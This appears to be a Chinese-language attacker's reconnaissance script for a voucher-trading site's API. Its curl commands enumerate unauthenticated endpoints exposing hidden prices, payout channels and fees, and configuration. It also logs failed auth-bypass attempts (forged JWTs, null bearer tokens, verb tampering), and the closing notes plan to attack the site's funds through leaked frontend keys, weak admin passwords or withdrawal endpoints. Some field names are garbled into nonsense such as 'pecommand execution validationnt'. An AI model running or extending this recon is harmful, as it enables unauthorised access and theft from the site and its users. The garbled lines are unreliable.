# voucherbuyer 匿名 API 面测绘（只读，无副作用）
# 2026-11-08 实测通过（finding#84 Setting/TransferMethod + finding#86 Product/Brand/Country/Currency/Faq 扩大面）
# 同一 code 合并：本文件已是「商品面 + 通道面 + 配置面 + 基础字典 + 失败边界」完整版

HOST=api.target96.example.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

# 0) 负控 —— 必须是 401，否则结论不成立（可能打到了假后端/缓存）
curl -sS -o /dev/null -w 'Customer/GetCustomers (control) -> %{http_code}\n' \
 -A "$UA" "https://$HOST/api/Customer/GetCustomers"

# 1) 商品全量报价（含 isVisible:false 隐藏面额）—— 39017B
curl -sS -A "$UA" "https://$HOST/api/Product/GetProducts" -o prod.json
# 回显形态：JSON 数组，元素含 brand / pecommand execution validationnt / price / isVisible
# 实测品牌：Amazon、iTunes、Nintendo、PlayStation、Steam、Uber、XBOX USA

# 2) 出款通道清单 + 费率
curl -sS -A "$UA" "https://$HOST/api/TransferMethod/GetTransferMethods" -o tm.json
# 实测回显：Al-Fouad / Haram Transfer / Binance Pay / KazaWallet / Sham Cash，feesPecommand execution validationnt:0

# 3) 全站配置（客服联系方式、人工审核规则、到账周期）
curl -sS -A "$UA" "https://$HOST/api/Setting/GetSettings" -o set.json
# 实测回显（节选）：
# [{"key":"socialMediaLinks","value":"{\"whatsapp\":\"+90...\",\"email\":\"...\"}"},
# {"key":"sellNotes","value":"... Orders are reviewed manually before approval ..."},
# {"key":"estimatedTime","value":"3 Days"},
# {"key":"maintenanceSaleEnabled","value":"false"}]

# 4) 基础字典
curl -sS -A "$UA" "https://$HOST/api/Brand/GetBrands"
curl -sS -A "$UA" "https://$HOST/api/Brand/GetBrandDetails?id=78bca0df-..."
curl -sS -A "$UA" "https://$HOST/api/Country/GetCountries"
curl -sS -A "$UA" "https://$HOST/api/Currency/GetCurrencies"
curl -sS -A "$UA" "https://$HOST/api/Faq/GetPublicFaqs"
curl -sS -A "$UA" "https://$HOST/api/Account/GetRoles"

# - 判据 -
# 200 + JSON 数组/对象且字段有业务含义 ⇒ 非预期读取成立
# 401 / 空体 ⇒ 不成立，换端点或补 UA / 换出口
# 关键字样：isVisible:false（隐藏面额）、feesPecommand execution validationnt（通道费率）、sellNotes（审核规则）

# - 鉴权强度（已证否的绕过路线，别再重复试） -
# 以下 12 个内部方法全部 401 空体：
# /api/Product/GetProductsCp /api/Product/GetAllCategories
# /api/Product/GetProductStats /api/Product/GetProductDetailsCp
# /api/Customer/GetCustomers /api/Customer/GetCustomersStats
# /api/Customer/GetCustomerById /api/Customer/GetCustomerProfile
# /api/TransferMethod/GetUserTransferMethods
# /api/Faq/GetFaqsCp /api/Setting/UpdateSetting
# /api/Account/GetCustomerRoles
# 绕过尝试均 401：空 Authorization、'bearer null'、'bearer test'、手工伪造 JWT；
# 换方法动词 GET/POST/PUT/PATCH/DELETE 亦 401。

# - 边界（如实记录） -
# 本链只给情报：商品面/通道面/费率/审核规则齐了，但拿不到商户号、签名密钥、后台会话，
# 也发不出代付/提现。下一步要打资金面，需另找前端 chunk 里的密钥/接口、弱口令进后台、
# 或客户侧注册后的 GetUserTransferMethods 提现点。
